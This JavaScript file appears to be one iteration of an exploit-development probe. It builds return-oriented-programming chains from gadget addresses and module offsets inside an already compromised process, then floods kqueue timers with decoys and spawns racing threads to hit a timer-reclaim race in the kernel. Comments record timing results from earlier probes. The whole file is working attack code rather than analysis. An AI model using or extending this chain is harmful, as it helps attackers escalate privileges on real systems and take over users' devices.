// probe147 — measure the victim task time under probe146's exact arms
// (compressed burst, anchored -7 wake).  Safe: no delete.
//
// probe146 swept deletes at 14.87..19.30 ms and still saw no oracle; either
// the task had already run or the reclaim missed.  This probe replaces the
// sweep with a blocking GET on the victims' kqueue after the wake and stamps
// it:
//
//   tv0 before wake arm | tvV victim arm | tvD decoy arm | tvW wake
//   -> blocking GET(K, 1, 100 ms) -> tvG
//
// tvG - tvW tells whether a delete at the wake instant would have won.
//
// probe144's arms all succeeded but the wake was a nanosleep issued after the
// variable-length arm (0.5-2.7 ms), so the delete landed ~0.8 ms after the
// victim callout and the small backlog had drained.
//
// This probe anchors everything to the chain start (t0):
//
//   t0   arm a stock EVFILT_TIMER (-7) on Kw: fflags=NOTE_USECONDS(4),
//        data=14450 -> fires ~t0+14.45 ms directly from the callout (not via
//        the system taskqueue), so the wake does not depend on the arm length.
//   t0+  arm 6 victims on K, ts=14250 us -> deadline ~t0+14.30 ms, ~150 us
//        after the whole decoy burst.
//   t0+  arm 768 decoys on Kd, ts_i = 14000 us - 1.0 us*i.  The wakeup-free
//        attach is a stable ~0.68 us and the 1.0 us slope keeps every wheel
//        insert at the head (O(1)), so the deadlines are spaced
//        ~0.32 us -> a ~3/us enqueue against a ~0.5/us drain.
//   t0+  spawn 8 blocking-GET ticklers on Kd.
//   blocking GET(Kw,1,100ms) -> wake ~t0+15 ms.
//   sweep: six attempts, each {nanosleep 800 us; EV_DELETE victim j;
//   EV_ADD two 99 s reclaimers}, then 100 ms sleep and the oracle GET.
//   A delete that arrives before the victim callout only cancels that one
//   victim; the others are untouched, so the six attempts sweep deletes from
//   ~tvW to ~tvW+4.5 ms, covering the timer thread's ~768*q lag.
const P147_NDEC = 768;
const P147_NVIC = 6;
const P147_NTICK = 8;
const P147_TIMER_US = 14450;
const P147_VIC_US = 14250;
const P147_C_US = 14000;
const P147_SLOPE_NS = 1000;
const P147_SLEEP2_US = 100000;
const P147_STEP_US = 800;

const P147_DEC_ID0 = 0x1000;
const P147_VIC_ID0 = 0x3000;
const P147_RCL_ID0 = 0x4000;
const P147_WAKE_ID = 0x7000;

function poc_run() {
  const t = native_context.targets;
  const b = Number(t.errno_fn) - OFFSETS.lk_errno;
  const S = (rva) => b + rva;
  const backing = native_context.stage.backing;
  const MOV_EDI = native_context.module + 0x25b5a51;

  const KEVENT = S(0x1b4b0);
  const KQUEUE = S(0x1d2d0);
  const GETPID = S(0x1ba50);
  const GETTIMEOFDAY = S(0x1d930);
  const THR_NEW = S(0x1d470);

  const m = (n) => {
    const p = malloc(n);
    for (let i = 0; i < n; i++) write8(p + i, 0);
    return p;
  };
  const US = 1n << 64n;
  const frac_ns = (ns) => (BigInt(ns) * US) / 1000000000n;

  const tsVic = m(16);
  write64(tsVic + 0, 0);
  write64(tsVic + 8, frac_ns(P147_VIC_US * 1000));
  const tsLong = m(16);
  write64(tsLong + 0, 99);
  write64(tsLong + 8, 0);
  const tsZero = m(16);
  write64(tsZero + 0, 0);
  write64(tsZero + 8, 0);
  const tsSleep2 = m(16);
  write64(tsSleep2 + 0, 0);
  write64(tsSleep2 + 8, BigInt(P147_SLEEP2_US) * 1000n);
  const tsStep = m(16);
  write64(tsStep + 0, 0);
  write64(tsStep + 8, BigInt(P147_STEP_US) * 1000n);
  const tsBlock = m(16);
  write64(tsBlock + 0, 0);
  write64(tsBlock + 8, 100000000n); // 100 ms

  const chAt = (cbase, i, ident, filter, flags, fflags, data, udata) => {
    const p = cbase + i * 0x20;
    write64(p + 0, ident);
    write16(p + 8, filter);
    write16(p + 10, flags);
    write32(p + 12, fflags);
    write64(p + 16, data);
    write64(p + 24, udata);
  };

  const decCh = m(P147_NDEC * 0x20);
  for (let i = 0; i < P147_NDEC; i++) {
    const ts = m(16);
    const ns = P147_C_US * 1000 - P147_SLOPE_NS * i;
    write64(ts + 0, 0);
    write64(ts + 8, frac_ns(ns));
    chAt(decCh, i, P147_DEC_ID0 + i, -15, 0x1 | 0x10, 0, ts, 0);
  }

  const vicCh = m(P147_NVIC * 0x20);
  for (let i = 0; i < P147_NVIC; i++)
    chAt(vicCh, i, P147_VIC_ID0 + i, -15, 0x1 | 0x10, 0, tsVic, 0);

  const sweepCh = m(P147_NVIC * 3 * 0x20);
  for (let j = 0; j < P147_NVIC; j++) {
    chAt(sweepCh, j * 3 + 0, P147_VIC_ID0 + j, -15, 0x2, 0, 0, 0);
    chAt(sweepCh, j * 3 + 1, P147_RCL_ID0 + j * 2 + 0, -15, 0x1 | 0x10, 0, tsLong, 0);
    chAt(sweepCh, j * 3 + 2, P147_RCL_ID0 + j * 2 + 1, -15, 0x1 | 0x10, 0, tsLong, 0);
  }

  const wakeCh = m(0x20);
  chAt(wakeCh, 0, P147_WAKE_ID, -7, 0x1 | 0x10, 4 /* NOTE_USECONDS */, P147_TIMER_US, 0);

  const evbuf = m(8 * 0x20);
  const evWake = m(0x20);
  const tv0 = m(16);
  const tvV = m(16);
  const tvD = m(16);
  const tvW = m(16);
  const tvE = m(16);
  const tvG = m(16);

  const threads = [];
  for (let k = 0; k < P147_NTICK; k++) {
    const st = m(0x800);
    const tl = m(0x40);
    const ct = m(8);
    const pt = m(8);
    const tev = m(0x20);
    const H = st + 0x400;
    const BODY = H + 16;
    let ci = 0;
    const e = (x) => {
      write64(H + ci * 8, x);
      ci++;
    };
    e(t.pop_rax);
    e(t.ret);
    e(t.pop_rdi);
    e(0);
    e(MOV_EDI);
    e(t.pop_rsi);
    e(0);
    e(t.pop_rdx);
    e(0);
    e(t.pop_rcx);
    e(tev);
    e(t.pop_r8);
    e(1);
    e(t.pop_r9);
    e(0);
    e(KEVENT);
    e(t.pop_rsp);
    e(BODY);
    const param = m(0x68);
    write64(param + 0x00, t.pop_rax);
    write64(param + 0x10, st);
    write64(param + 0x18, 0x400);
    write64(param + 0x20, tl);
    write64(param + 0x30, ct);
    write64(param + 0x38, pt);
    threads.push({ st, H, param });
  }
  const patchKdSlots = (addr) => {
    for (const th of threads) write64(th.H + 16 + 8, addr);
  };

  const calls = [];
  const nextSlot = () => backing + RESULT_OFF + (calls.length + 1) * 8;

  const kwSlot = nextSlot();
  calls.push({ address: KQUEUE, args: [], tag: 'kqw' });
  const kdSlot = nextSlot();
  calls.push({ address: KQUEUE, args: [], tag: 'kqd' });
  const kSlot = nextSlot();
  calls.push({ address: KQUEUE, args: [], tag: 'kq' });

  calls.push({ raw: [t.pop_rdi, tv0, t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tv0' });
  calls.push({ raw: [t.pop_rdi, kwSlot, MOV_EDI], tag: 'rdKw' });
  calls.push({ raw: [t.pop_r8, 0, t.pop_r9, 0], tag: 'zero89' });
  const wakeSlot = nextSlot();
  calls.push({
    raw: [t.pop_rsi, wakeCh, t.pop_rdx, 1, t.pop_rcx, 0, KEVENT, t.pop_rdi, wakeSlot, t.store_rax],
    tag: 'wake',
  });

  // victims first, so their deadline is anchored to t0 and sits after the burst
  calls.push({ raw: [t.pop_rdi, kSlot, MOV_EDI], tag: 'rdK' });
  const vicSlot = nextSlot();
  calls.push({
    raw: [t.pop_rsi, vicCh, t.pop_rdx, P147_NVIC, t.pop_rcx, 0, KEVENT, t.pop_rdi, vicSlot, t.store_rax],
    tag: 'vic',
  });
  calls.push({ raw: [t.pop_rdi, tvV, t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tvV' });

  // decoy burst
  calls.push({ raw: [t.pop_rdi, kdSlot, MOV_EDI], tag: 'rdKd' });
  const decSlot = nextSlot();
  calls.push({
    raw: [t.pop_rsi, decCh, t.pop_rdx, P147_NDEC, t.pop_rcx, 0, KEVENT, t.pop_rdi, decSlot, t.store_rax],
    tag: 'dec',
  });
  calls.push({ raw: [t.pop_rdi, tvD, t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tvD' });

  for (let k = 0; k < P147_NTICK; k++)
    calls.push({ address: THR_NEW, args: [threads[k].param, 0x68], tag: 'thr' + k });

  // anchored wake: block on the stock timer's kqueue
  calls.push({ raw: [t.pop_rdi, kwSlot, MOV_EDI], tag: 'rdKw2' });
  const wgSlot = nextSlot();
  calls.push({
    raw: [
      t.pop_rsi, 0,
      t.pop_rdx, 0,
      t.pop_rcx, evWake,
      t.pop_r8, 1,
      t.pop_r9, tsBlock,
      KEVENT,
      t.pop_rdi, wgSlot, t.store_rax,
    ],
    tag: 'wget',
  });
  calls.push({ raw: [t.pop_rdi, tvW, t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tvW' });

  calls.push({ raw: [t.pop_rdi, kSlot, MOV_EDI], tag: 'rdK2' });
  const gSlot = nextSlot();
  calls.push({
    raw: [
      t.pop_rsi, 0,
      t.pop_rdx, 0,
      t.pop_rcx, evbuf,
      t.pop_r8, 1,
      t.pop_r9, tsBlock,
      KEVENT,
      t.pop_rdi, gSlot, t.store_rax,
    ],
    tag: 'blk',
  });
  calls.push({ raw: [t.pop_rdi, tvG, t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tvG' });

  calls.push({
    raw: [t.pop_rax, 240, t.pop_rdi, tsSleep2, t.pop_rsi, 0, t.syscall_wrapper],
    tag: 'sleep2',
  });
  calls.push({ raw: [t.pop_rdi, tvE, t.pop_rsi, 0, GETTIMEOFDAY], tag: 'tvE' });

  const getSlot = nextSlot();
  calls.push({
    raw: [
      t.pop_rdi, kSlot, MOV_EDI,
      t.pop_rsi, 0,
      t.pop_rdx, 0,
      t.pop_rcx, evbuf,
      t.pop_r8, 8,
      t.pop_r9, tsZero,
      KEVENT,
      t.pop_rdi, getSlot, t.store_rax,
    ],
    tag: 'get',
  });

  calls.push({ address: t.errno_fn, args: [], tag: 'errno' });

  patchKdSlots(kdSlot);

  const outputs = [
    { tag: 'ev', addr: evbuf, length: 64 },
    { tag: 'evw', addr: evWake, length: 32 },
    { tag: 'tv0', addr: tv0, length: 16 },
    { tag: 'tvV', addr: tvV, length: 16 },
    { tag: 'tvD', addr: tvD, length: 16 },
    { tag: 'tvW', addr: tvW, length: 16 },
    { tag: 'tvE', addr: tvE, length: 16 },
  ];
  outputs.push({ tag: 'tvG', addr: tvG, length: 16 });
  globalThis.PROBE_OUTPUTS = outputs;
  return calls;
}
